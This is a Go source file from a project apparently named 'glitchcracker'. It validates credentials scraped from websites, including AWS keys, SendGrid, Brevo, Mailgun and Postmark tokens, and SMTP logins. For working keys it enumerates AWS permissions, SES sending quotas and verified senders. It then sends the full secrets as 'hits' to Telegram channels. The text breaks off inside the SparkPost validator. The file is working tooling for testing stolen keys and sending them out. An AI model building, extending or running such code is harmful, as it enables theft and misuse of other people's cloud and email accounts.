// Package validator handles credential validation and Telegram routing.
// Each service is validated via its own goroutine pool.
// Valid hits → ValidHitsChannelId
// Invalid hits → InvalidHitsChannelId (with reason)
// Duplicates are dropped silently.
package validator

import (
	"bytes"
	"crypto/hmac"
	"crypto/sha256"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/smtp"
	"os"
	"regexp"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"glitchcracker/models"
)

// ─── Public types ─────────────────────────────────────────────────────────

// ValidationResult holds what we found after verifying a credential
type ValidationResult struct {
	Service  string
	Valid    bool
	Details  string // human-readable quota / info
	Error    string
}

// Config for the validator
type Config struct {
	BotToken             string
	ValidHitsChannelID   string
	InvalidHitsChannelID string
	Workers              int // goroutines for validation queue
}

// Service is the main entry point
type Service struct {
	cfg           Config
	client        *http.Client
	queue         chan *models.ScrapingResult
	seen          sync.Map   // deduplication: key → struct{}
	hitCounter    int
	counterMu     sync.Mutex
	wg            sync.WaitGroup
	activeWorkers int64 // tracks workers currently validating (not just queue size)
	failedMu      sync.Mutex
	failedMsgs    []failedMsg // messages that failed all retries
}

type failedMsg struct {
	ChatID string `json:"chat_id"`
	Text   string `json:"text"`
	Time   string `json:"time"`
}

// New creates a Validator service and starts background workers
func New(cfg Config) *Service {
	if cfg.Workers <= 0 {
		cfg.Workers = 20
	}
	s := &Service{
		cfg:   cfg,
		queue: make(chan *models.ScrapingResult, 10000),
		client: &http.Client{
			Timeout: 15 * time.Second,
			Transport: &http.Transport{
				TLSClientConfig:     &tls.Config{InsecureSkipVerify: true},
				MaxIdleConns:        200,
				IdleConnTimeout:     30 * time.Second,
				DialContext:         (&net.Dialer{Timeout: 8 * time.Second}).DialContext,
			},
		},
	}
	for i := 0; i < cfg.Workers; i++ {
		s.wg.Add(1)
		go s.worker()
	}
	return s
}

// Submit enqueues a result for validation (non-blocking)
func (s *Service) Submit(r *models.ScrapingResult) {
	key := dedupKey(r)
	if key == "" {
		return
	}
	if _, loaded := s.seen.LoadOrStore(key, struct{}{}); loaded {
		return // duplicate
	}
	// Block if queue is full (backpressure) instead of dropping
	s.queue <- r
}

// Drain waits for all pending validations to complete (call before printing "scan done")
func (s *Service) Drain() {
	// Wait for queue to be fully consumed
	for len(s.queue) > 0 {
		time.Sleep(200 * time.Millisecond)
	}
	// Wait for ALL active workers to finish their current validation + Telegram send
	// This is critical: a worker doing AWS SES multi-region can take 30+ seconds
	for {
		active := atomic.LoadInt64(&s.activeWorkers)
		if active == 0 {
			break
		}
		printTs("\033[36m[DRAIN]\033[0m Attente de %d validations en cours...", active)
		time.Sleep(1 * time.Second)
	}
	// Flush any failed messages to disk
	s.flushFailedMessages()
}

// Close waits for all pending validations to finish
func (s *Service) Close() {
	close(s.queue)
	s.wg.Wait()
}

// ─── Worker ───────────────────────────────────────────────────────────────

func (s *Service) worker() {
	defer s.wg.Done()
	for r := range s.queue {
		atomic.AddInt64(&s.activeWorkers, 1)
		s.safeValidate(r)
		atomic.AddInt64(&s.activeWorkers, -1)
	}
}

// safeValidate wraps validate() with panic recovery to prevent worker death
func (s *Service) safeValidate(r *models.ScrapingResult) {
	defer func() {
		if rec := recover(); rec != nil {
			logTGError(fmt.Sprintf("[PANIC] worker recovered: %v | URL: %s | Path: %s", rec, r.Url, r.Path))
			// Still try to send as a raw hit so it's not lost
			s.sendRawFallback(r)
		}
	}()
	s.validate(r)
}

func (s *Service) validate(r *models.ScrapingResult) {
	switch {
	case r.AKIA != "" && r.SecretKey != "":
		s.validateAWS(r)
	case r.SendGridApiKey != "":
		s.validateSendGrid(r)
	case r.BrevoApiKey != "":
		s.validateBrevo(r)
	case r.MailgunApiKey != "" || r.NewMailgunApiKey != "":
		if r.MailgunApiKey == "" {
			r.MailgunApiKey = r.NewMailgunApiKey
		}
		s.validateMailgun(r)
	case r.PostmarkApiKey != "":
		s.validatePostmark(r)
	case r.SparkpostApiKey != "":
		s.validateSparkpost(r)
	case r.TwilioAccountSid != "" && r.TwilioAuthToken != "":
		s.validateTwilio(r)
	case r.TwilioEncoded != "":
		s.sendRawHit(r, "Twilio Encoded", "🔑 Twilio Encoded Auth", r.TwilioEncoded)
	case r.SmtpMailHost != "" && r.SmtpMailPassword != "":
		s.validateSMTP(r)
	case r.SmtpMailHost != "":
		// SMTP with host but no password — send as raw hit instead of dropping
		s.sendRawHit(r, "SMTP", fmt.Sprintf("🖥️ Host: %s\n👤 User: %s", r.SmtpMailHost, r.SmtpMailUsername), "")
	case r.StripeSecretKey != "":
		s.validateStripe(r)
	case r.GitHubAccessToken != "":
		s.validateGitHub(r)
	// These services don't have full API validators — send raw hit directly
	case r.MandrillAppApiKey != "":
		s.sendRawHit(r, "Mandrill", "🔑 Mandrill API Key", r.MandrillAppApiKey)
	case r.XSMTPApiKey != "" || r.EmailSmtpApiKey != "":
		key := r.XSMTPApiKey
		if key == "" {
			key = r.EmailSmtpApiKey
		}
		s.sendRawHit(r, "XSMTP/Email", "🔑 SMTP API Key", key)
	case r.MailersendApiKey != "":
		s.sendRawHit(r, "Mailersend", "🔑 Mailersend API Key", r.MailersendApiKey)
	case r.TencentAccessKey != "":
		s.sendRawHit(r, "Tencent Cloud", "🔑 Tencent Access Key", r.TencentAccessKey)
	case r.AliyunAccessKeyId != "" && r.AliyunAccessKeySecret != "":
		s.sendRawHit(r, "Aliyun", fmt.Sprintf("🔑 Key ID: %s\n🗝️ Secret: %s", r.AliyunAccessKeyId, r.AliyunAccessKeySecret), "")
	default:
		// Fallback: send raw hit for any credential we have
		s.sendRawFallback(r)
	}
}

// ─── AWS ─────────────────────────────────────────────────────────────────

type awsSESResult struct {
	valid          bool
	accountID      string
	userARN        string
	region         string
	sesEnabled     bool
	sesTotalQuota  int
	sesRegions     []sesRegionInfo
	sesVerified    int
	err            string
}

type sesRegionInfo struct {
	Region  string
	Quota   int
	Senders []string
}

var awsRegions = []string{
	"us-east-1", "us-east-2", "us-west-1", "us-west-2",
	"eu-west-1", "eu-west-2", "eu-west-3", "eu-central-1", "eu-north-1",
	"ap-south-1", "ap-northeast-1", "ap-northeast-2",
	"ap-southeast-1", "ap-southeast-2",
	"ca-central-1", "sa-east-1",
}

func (s *Service) validateAWS(r *models.ScrapingResult) {
	res := s.checkAWS(r.AKIA, r.SecretKey)
	hitID := s.nextHit()

	if res.valid && res.sesEnabled {
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
			"🟢 <b>HIT #%d │ ☁️ AWS SES ☁️</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
			"🔗 <b>URL:</b> <code>%s</code>\n"+
			"📂 <b>Path:</b> <code>%s</code>\n\n"+
			"🔑 <b>AKIA:</b> <code>%s</code>\n"+
			"🔐 <b>Secret:</b> <code>%s</code>\n\n"+
			"🏛️ <b>Account:</b> %s\n"+
			"👤 <b>ARN:</b> %s\n"+
			"🌍 <b>Region:</b> %s\n\n"+
			"📊 <b>QUOTAS SES:</b>\n"+
			"📧 Total: <b>%d emails/jour</b>\n"+
			"🌍 Régions actives: %d\n"+
			"📬 Senders vérifiés: %d\n\n",
			hitID, r.Url, r.Path,
			r.AKIA, r.SecretKey,
			res.accountID, res.userARN, res.region,
			res.sesTotalQuota, len(res.sesRegions), res.sesVerified,
		)
		for _, rd := range res.sesRegions {
			msg += fmt.Sprintf("🔘 <b>%s</b> — %d/jour", rd.Region, rd.Quota)
			if len(rd.Senders) > 0 {
				msg += fmt.Sprintf(" | 📧 %s", strings.Join(rd.Senders[:min(3, len(rd.Senders))], ", "))
			}
			msg += "\n"
		}
		msg += fmt.Sprintf("\n✅ <b>Status:</b> FULL ACCESS\n⏱️ %s", ts())
		s.sendHTML(s.cfg.ValidHitsChannelID, msg)
		printTs("\033[32m[VALID]\033[0m AWS at \033[36m%s\033[0m | Account: %s | ARN: %s", r.Url, res.accountID, res.userARN)

	} else if res.valid && !res.sesEnabled {
		// Valid creds but SES not active → test S3, SNS, EC2, IAM for any access
		perms := s.checkAWSExtended(r.AKIA, r.SecretKey, res.region)
		hasAccess := false
		for _, p := range perms {
			if p.ok {
				hasAccess = true
				break
			}
		}

		// Build permissions summary
		permLines := ""
		for _, p := range perms {
			if p.ok {
				permLines += fmt.Sprintf("✅ <b>%s</b> (%s): %s\n", p.service, p.action, p.details)
			} else {
				permLines += fmt.Sprintf("❌ <b>%s</b> (%s)\n", p.service, p.action)
			}
		}

		channel := s.cfg.InvalidHitsChannelID
		status := "🟠"
		label := "AWS VALIDE"
		if hasAccess {
			channel = s.cfg.ValidHitsChannelID
			status = "🟢"
			label = "AWS VALIDE (Accès confirmé)"
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
			"%s <b>HIT #%d │ ☁️ %s ☁️</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
			"🔗 <b>URL:</b> <code>%s</code>\n"+
			"📂 <b>Path:</b> <code>%s</code>\n\n"+
			"🔑 <b>AKIA:</b> <code>%s</code>\n"+
			"🔐 <b>Secret:</b> <code>%s</code>\n\n"+
			"🏛️ <b>Account:</b> %s\n"+
			"👤 <b>ARN:</b> %s\n"+
			"🌍 <b>Region:</b> %s\n\n"+
			"🔐 <b>PERMISSIONS:</b>\n%s\n"+
			"⏱️ %s",
			status, hitID, label, r.Url, r.Path,
			r.AKIA, r.SecretKey,
			res.accountID, res.userARN, res.region,
			permLines, ts())
		s.sendHTML(channel, msg)
		printTs("\033[32m[VALID]\033[0m AWS at \033[36m%s\033[0m | Account: %s | No SES", r.Url, res.accountID)

	} else {
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
			"🔴 <b>HIT #%d │ ☁️ AWS ☁️</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🔗 <b>URL:</b> <code>%s</code>\n"+
			"📂 <b>Path:</b> <code>%s</code>\n\n"+
			"🔑 <b>AKIA:</b> <code>%s</code>\n"+
			"🔐 <b>Secret:</b> <code>%s</code>\n\n"+
			"❌ <b>Erreur:</b> %s\n"+
			"⏱️ %s",
			hitID, r.Url, r.Path, r.AKIA, r.SecretKey, res.err, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m AWS at \033[36m%s\033[0m × (%s)", r.Url, res.err)
	}
}

func (s *Service) checkAWS(akia, secret string) awsSESResult {
	res := awsSESResult{}

	// STS call to validate credentials
	for _, region := range awsRegions {
		body, err := s.awsRequest("sts", region, akia, secret, "Action=GetCallerIdentity&Version=2011-06-15")
		if err != nil {
			continue
		}
		if strings.Contains(body, "<Account>") {
			res.valid = true
			res.accountID = extractXML(body, "Account")
			res.userARN = extractXML(body, "Arn")
			res.region = region
			break
		}
		if strings.Contains(body, "AccessDenied") {
			res.valid = true
			res.accountID = "AccessDenied"
			res.region = region
			break
		}
		if strings.Contains(body, "InvalidClientTokenId") || strings.Contains(body, "SignatureDoesNotMatch") {
			res.err = "Invalid credentials"
			return res
		}
	}

	if !res.valid {
		if res.err == "" {
			res.err = "Invalid credentials or all regions unreachable"
		}
		return res
	}

	// Check SES quota in each region
	verifiedEmails := make(map[string]bool)
	for _, region := range awsRegions {
		// Get quota
		quota, err := s.awsRequest("email", region, akia, secret, "Action=GetSendQuota")
		if err != nil {
			continue
		}
		maxSend := extractXML(quota, "Max24HourSend")
		if maxSend == "" || maxSend == "0" || maxSend == "-1" {
			continue
		}
		maxVal := 0
		fmt.Sscanf(maxSend, "%f", &maxVal)
		if maxVal <= 0 {
			continue
		}
		// Get identities
		idBody, err := s.awsRequest("email", region, akia, secret, "Action=ListIdentities&MaxItems=50&IdentityType=EmailAddress")
		senders := []string{}
		if err == nil {
			senders = extractXMLList(idBody, "member")
		}
		ri := sesRegionInfo{Region: region, Quota: maxVal, Senders: senders}
		res.sesRegions = append(res.sesRegions, ri)
		res.sesTotalQuota += maxVal
		for _, s := range senders {
			verifiedEmails[s] = true
		}
	}

	if len(res.sesRegions) > 0 {
		res.sesEnabled = true
		res.sesVerified = len(verifiedEmails)
	}
	return res
}

// ─── AWS Extended Permissions ─────────────────────────────────────────────

type awsPerm struct {
	service string
	action  string
	ok      bool
	details string
}

func (s *Service) checkAWSExtended(akia, secret, region string) []awsPerm {
	if region == "" {
		region = "us-east-1"
	}
	var perms []awsPerm

	// ── SES: Full multi-region scan (GetSendQuota + ListIdentities + SendingEnabled) ──
	sesPerms := s.checkSESPermissions(akia, secret)
	perms = append(perms, sesPerms...)

	// S3 ListBuckets (global, no region)
	s3body, s3err := s.awsRequestS3(akia, secret)
	if s3err == nil && strings.Contains(s3body, "<Bucket>") {
		buckets := extractXMLList(s3body, "Name")
		detail := fmt.Sprintf("%d bucket(s): %s", len(buckets), strings.Join(buckets[:min(5, len(buckets))], ", "))
		perms = append(perms, awsPerm{"S3", "ListBuckets", true, detail})
	} else {
		perms = append(perms, awsPerm{"S3", "ListBuckets", false, ""})
	}

	// SNS ListTopics
	if body, err := s.awsRequest("sns", region, akia, secret, "Action=ListTopics"); err == nil {
		if strings.Contains(body, "<TopicArn>") {
			topics := extractXMLList(body, "TopicArn")
			perms = append(perms, awsPerm{"SNS", "ListTopics", true, fmt.Sprintf("%d topic(s)", len(topics))})
		} else {
			perms = append(perms, awsPerm{"SNS", "ListTopics", false, ""})
		}
	}

	// EC2 DescribeInstances
	if body, err := s.awsRequest("ec2", region, akia, secret, "Action=DescribeInstances&Version=2016-11-15"); err == nil {
		if strings.Contains(body, "<instanceId>") || strings.Contains(body, "<reservationId>") {
			perms = append(perms, awsPerm{"EC2", "DescribeInstances", true, "Instances accessibles"})
		} else {
			perms = append(perms, awsPerm{"EC2", "DescribeInstances", false, ""})
		}
	}

	// IAM GetUser
	if body, err := s.awsRequest("iam", "us-east-1", akia, secret, "Action=GetUser"); err == nil {
		userName := extractXML(body, "UserName")
		arn := extractXML(body, "Arn")
		if userName != "" {
			perms = append(perms, awsPerm{"IAM", "GetUser", true, fmt.Sprintf("User: %s | ARN: %s", userName, arn)})

			// IAM ListUserPolicies — enumerate inline policies
			if polBody, polErr := s.awsRequest("iam", "us-east-1", akia, secret,
				"Action=ListUserPolicies&UserName="+userName); polErr == nil {
				policies := extractXMLList(polBody, "member")
				if len(policies) > 0 {
					perms = append(perms, awsPerm{"IAM", "ListUserPolicies", true,
						fmt.Sprintf("%d inline: %s", len(policies), strings.Join(policies[:min(5, len(policies))], ", "))})
				}
			}

			// IAM ListAttachedUserPolicies — enumerate managed policies
			if attBody, attErr := s.awsRequest("iam", "us-east-1", akia, secret,
				"Action=ListAttachedUserPolicies&UserName="+userName); attErr == nil {
				policyNames := extractXMLList(attBody, "PolicyName")
				if len(policyNames) > 0 {
					perms = append(perms, awsPerm{"IAM", "ListAttachedPolicies", true,
						fmt.Sprintf("%d managed: %s", len(policyNames), strings.Join(policyNames[:min(5, len(policyNames))], ", "))})
				}
			}
		} else {
			perms = append(perms, awsPerm{"IAM", "GetUser", false, ""})
		}
	}

	return perms
}

// checkSESPermissions performs a deep SES permission scan across all regions
func (s *Service) checkSESPermissions(akia, secret string) []awsPerm {
	var perms []awsPerm
	var activeRegions []string
	totalQuota := 0
	allSenders := make(map[string]bool)
	allDomains := make(map[string]bool)
	sendingEnabled := false

	for _, region := range awsRegions {
		// GetSendQuota
		quota, err := s.awsRequest("email", region, akia, secret, "Action=GetSendQuota")
		if err != nil {
			continue
		}
		if strings.Contains(quota, "Error") || strings.Contains(quota, "AccessDenied") {
			continue
		}
		maxSend := extractXML(quota, "Max24HourSend")
		sentLast24 := extractXML(quota, "SentLast24Hours")
		maxRate := extractXML(quota, "MaxSendRate")
		if maxSend == "" || maxSend == "0" || maxSend == "-1" {
			continue
		}
		maxVal := 0
		fmt.Sscanf(maxSend, "%f", &maxVal)
		if maxVal <= 0 {
			continue
		}

		activeRegions = append(activeRegions, region)
		totalQuota += maxVal

		perms = append(perms, awsPerm{"SES", "GetSendQuota:" + region, true,
			fmt.Sprintf("Max: %s/jour | Envoyés: %s | Rate: %s/s", maxSend, sentLast24, maxRate)})

		// ListIdentities — EmailAddress
		if idBody, idErr := s.awsRequest("email", region, akia, secret,
			"Action=ListIdentities&MaxItems=100&IdentityType=EmailAddress"); idErr == nil {
			emails := extractXMLList(idBody, "member")
			for _, e := range emails {
				allSenders[e] = true
			}
			if len(emails) > 0 {
				perms = append(perms, awsPerm{"SES", "ListIdentities(Email):" + region, true,
					fmt.Sprintf("%d: %s", len(emails), strings.Join(emails[:min(5, len(emails))], ", "))})
			}
		}

		// ListIdentities — Domain
		if domBody, domErr := s.awsRequest("email", region, akia, secret,
			"Action=ListIdentities&MaxItems=100&IdentityType=Domain"); domErr == nil {
			domains := extractXMLList(domBody, "member")
			for _, d := range domains {
				allDomains[d] = true
			}
			if len(domains) > 0 {
				perms = append(perms, awsPerm{"SES", "ListIdentities(Domain):" + region, true,
					fmt.Sprintf("%d: %s", len(domains), strings.Join(domains[:min(3, len(domains))], ", "))})
			}
		}

		// GetAccountSendingEnabled (only check once if we haven't confirmed yet)
		if !sendingEnabled {
			if enBody, enErr := s.awsRequest("email", region, akia, secret,
				"Action=GetAccountSendingEnabled"); enErr == nil {
				enabled := extractXML(enBody, "Enabled")
				if strings.ToLower(enabled) == "true" {
					sendingEnabled = true
				}
			}
		}
	}

	// Summary line
	if len(activeRegions) > 0 {
		status := "🟢 ACTIVÉ"
		if !sendingEnabled {
			status = "🟠 SANDBOX"
		}
		summary := fmt.Sprintf("%s | %d régions | Quota total: %d/jour | %d senders | %d domaines",
			status, len(activeRegions), totalQuota, len(allSenders), len(allDomains))
		// Insert summary at the beginning
		perms = append([]awsPerm{{"SES", "RÉSUMÉ", true, summary}}, perms...)
	} else {
		perms = append(perms, awsPerm{"SES", "GetSendQuota", false, "Aucune région SES active"})
	}

	return perms
}

// awsRequestS3 makes a GET request to list S3 buckets (different endpoint format)
func (s *Service) awsRequestS3(akia, secret string) (string, error) {
	req, err := http.NewRequest("GET", "https://s3.amazonaws.com/", nil)
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	signAWS(req, "s3", "us-east-1", akia, secret, "")
	resp, err := s.client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	return string(b), nil
}

// awsRequest makes a simple query-string AWS API call via SigV4
func (s *Service) awsRequest(svc, region, akia, secret, params string) (string, error) {
	// Use the query endpoint
	endpoint := fmt.Sprintf("https://%s.%s.amazonaws.com/", svc, region)
	if svc == "email" {
		endpoint = fmt.Sprintf("https://email.%s.amazonaws.com/", region)
	}
	req, err := http.NewRequest("POST", endpoint, strings.NewReader(params))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	// AWS SigV4 signing
	signAWS(req, svc, region, akia, secret, params)
	resp, err := s.client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 256*1024))
	return string(b), nil
}

// ─── SendGrid ────────────────────────────────────────────────────────────

func (s *Service) validateSendGrid(r *models.ScrapingResult) {
	hitID := s.nextHit()
	key := r.SendGridApiKey
	headers := map[string]string{"Authorization": "Bearer " + key}

	// Validate via account endpoint
	body, status, err := s.httpGet("https://api.sendgrid.com/v3/user/account", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 💌 SENDGRID 💌</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, key, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m SendGrid at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var acct map[string]interface{}
	json.Unmarshal([]byte(body), &acct)
	acctType := strOrDefault(acct, "type", "unknown")

	// Get credits
	credBody, credStatus, _ := s.httpGet("https://api.sendgrid.com/v3/user/credits", headers)
	quotaStr := "N/A"
	if credStatus == 200 {
		var credits map[string]interface{}
		json.Unmarshal([]byte(credBody), &credits)
		total := intFromMap(credits, "total")
		remain := intFromMap(credits, "remain")
		used := intFromMap(credits, "used")
		quotaStr = fmt.Sprintf("%d used / %d total (%d remaining)", used, total, remain)
	}

	// Get verified senders
	sendersBody, sendersStatus, _ := s.httpGet("https://api.sendgrid.com/v3/verified_senders", headers)
	froms := []string{}
	if sendersStatus == 200 {
		var sd map[string]interface{}
		json.Unmarshal([]byte(sendersBody), &sd)
		if results, ok := sd["results"].([]interface{}); ok {
			for _, res := range results {
				if m, ok := res.(map[string]interface{}); ok {
					if fe, ok := m["from_email"].(string); ok && fe != "" {
						froms = append(froms, fe)
					}
				}
			}
		}
	}

	fromStr := "Aucun"
	if len(froms) > 0 {
		fromStr = strings.Join(froms[:min(5, len(froms))], ", ")
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 💌 SENDGRID 💌</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>API Key:</b>\n<code>%s</code>\n\n"+
		"💼 <b>Type compte:</b> %s\n"+
		"📊 <b>Quota:</b> %s\n"+
		"📬 <b>From:</b> %s\n\n"+
		"✅ SMTP: Disponible\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, key, acctType, quotaStr, fromStr, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m SendGrid at \033[36m%s\033[0m | Company: %s | Quota: %s", r.Url, acctType, quotaStr)
}

// ─── Brevo ───────────────────────────────────────────────────────────────

func (s *Service) validateBrevo(r *models.ScrapingResult) {
	hitID := s.nextHit()
	key := r.BrevoApiKey
	headers := map[string]string{"api-key": key}

	body, status, err := s.httpGet("https://api.brevo.com/v3/account", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 📨 BREVO 📨</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, key, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m Brevo at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var acct map[string]interface{}
	json.Unmarshal([]byte(body), &acct)

	companyName := strOrDefault(acct, "companyName", "N/A")
	email := strOrDefault(acct, "email", "N/A")

	credits := 0
	creditsType := "N/A"
	if plans, ok := acct["plan"].([]interface{}); ok && len(plans) > 0 {
		if plan, ok := plans[0].(map[string]interface{}); ok {
			credits = int(floatFromMap(plan, "credits"))
			creditsType = strOrDefault(plan, "creditsType", "N/A")
		}
	}

	// Stats today
	today := time.Now().Format("2006-01-02")
	statsURL := fmt.Sprintf("https://api.brevo.com/v3/smtp/statistics/aggregatedReport?startDate=%s&endDate=%s", today, today)
	statsBody, statsStatus, _ := s.httpGet(statsURL, headers)
	sentToday := 0
	if statsStatus == 200 {
		var stats map[string]interface{}
		json.Unmarshal([]byte(statsBody), &stats)
		sentToday = int(floatFromMap(stats, "requests"))
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 📨 BREVO 📨</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>API Key:</b>\n<code>%s</code>\n\n"+
		"🏢 <b>Société:</b> %s\n"+
		"📧 <b>Email:</b> %s\n"+
		"📊 <b>Crédits:</b> %d (%s)\n"+
		"📈 <b>Envoyés aujourd'hui:</b> %d\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, key, companyName, email, credits, creditsType, sentToday, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m Brevo at \033[36m%s\033[0m | Company: %s | Credits: %d", r.Url, companyName, credits)
}

// ─── Mailgun ──────────────────────────────────────────────────────────────

func (s *Service) validateMailgun(r *models.ScrapingResult) {
	hitID := s.nextHit()
	key := r.MailgunApiKey

	body, status, err := s.httpGetBasicAuth("https://api.mailgun.net/v3/domains", "api", key)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 📧 MAILGUN 📧</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, key, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m Mailgun at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var data map[string]interface{}
	json.Unmarshal([]byte(body), &data)

	domains := []string{}
	if items, ok := data["items"].([]interface{}); ok {
		for _, item := range items {
			if m, ok := item.(map[string]interface{}); ok {
				if name, ok := m["name"].(string); ok {
					domains = append(domains, name)
				}
			}
		}
	}
	domainStr := "Aucun"
	if len(domains) > 0 {
		domainStr = strings.Join(domains, ", ")
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 📧 MAILGUN 📧</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>API Key:</b>\n<code>%s</code>\n\n"+
		"🌐 <b>Domaines:</b> %s\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, key, domainStr, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m Mailgun at \033[36m%s\033[0m", r.Url)
}

// ─── Postmark ─────────────────────────────────────────────────────────────

func (s *Service) validatePostmark(r *models.ScrapingResult) {
	hitID := s.nextHit()
	key := r.PostmarkApiKey
	headers := map[string]string{"X-Postmark-Server-Token": key}

	body, status, err := s.httpGet("https://api.postmarkapp.com/server", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
		msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n🔴 <b>HIT #%d │ 📩 POSTMARK 📩</b>\n<b>❌ INVALIDE ❌</b>\n\n"+
			"🌐 <code>%s</code>\n📁 <code>%s</code>\n\n"+
			"🔑 <code>%s</code>\n\n❌ %s\n⏱️ %s",
			hitID, r.Url, r.Path, key, errMsg, ts())
		s.sendHTML(s.cfg.InvalidHitsChannelID, msg)
		printTs("\033[31m[INVALID]\033[0m Postmark at \033[36m%s\033[0m × (%s)", r.Url, errMsg)
		return
	}

	var srvInfo map[string]interface{}
	json.Unmarshal([]byte(body), &srvInfo)
	name := strOrDefault(srvInfo, "Name", "N/A")

	// Stats
	statsBody, _, _ := s.httpGet("https://api.postmarkapp.com/stats/outbound", headers)
	sent := 0
	if statsBody != "" {
		var stats map[string]interface{}
		json.Unmarshal([]byte(statsBody), &stats)
		sent = int(floatFromMap(stats, "Sent"))
	}

	msg := fmt.Sprintf("⚜️ <b>Gaúcho</b> ⚜️\n━━━━━━━━━━━━━━━━━\n\n"+
		"🟢 <b>HIT #%d │ 📩 POSTMARK 📩</b>\n<b>✅ VÉRIFIÉ VALIDE ✅</b>\n\n"+
		"🔗 <b>URL:</b> <code>%s</code>\n"+
		"📂 <b>Path:</b> <code>%s</code>\n\n"+
		"🔑 <b>Server Token:</b>\n<code>%s</code>\n\n"+
		"🖥️ <b>Serveur:</b> %s\n"+
		"📈 <b>Emails envoyés:</b> %d\n\n"+
		"⏱️ %s",
		hitID, r.Url, r.Path, key, name, sent, ts())
	s.sendHTML(s.cfg.ValidHitsChannelID, msg)
	printTs("\033[32m[VALID]\033[0m Postmark at \033[36m%s\033[0m", r.Url)
}

// ─── SparkPost ────────────────────────────────────────────────────────────

func (s *Service) validateSparkpost(r *models.ScrapingResult) {
	hitID := s.nextHit()
	key := r.SparkpostApiKey
	headers := map[string]string{"Authorization": key}

	body, status, err := s.httpGet("https://api.sparkpost.com/api/v1/account", headers)
	if err != nil || status != 200 {
		errMsg := fmt.Sprintf("HTTP %d", status)
		if err != nil {
			errMsg = err.Error()
		}
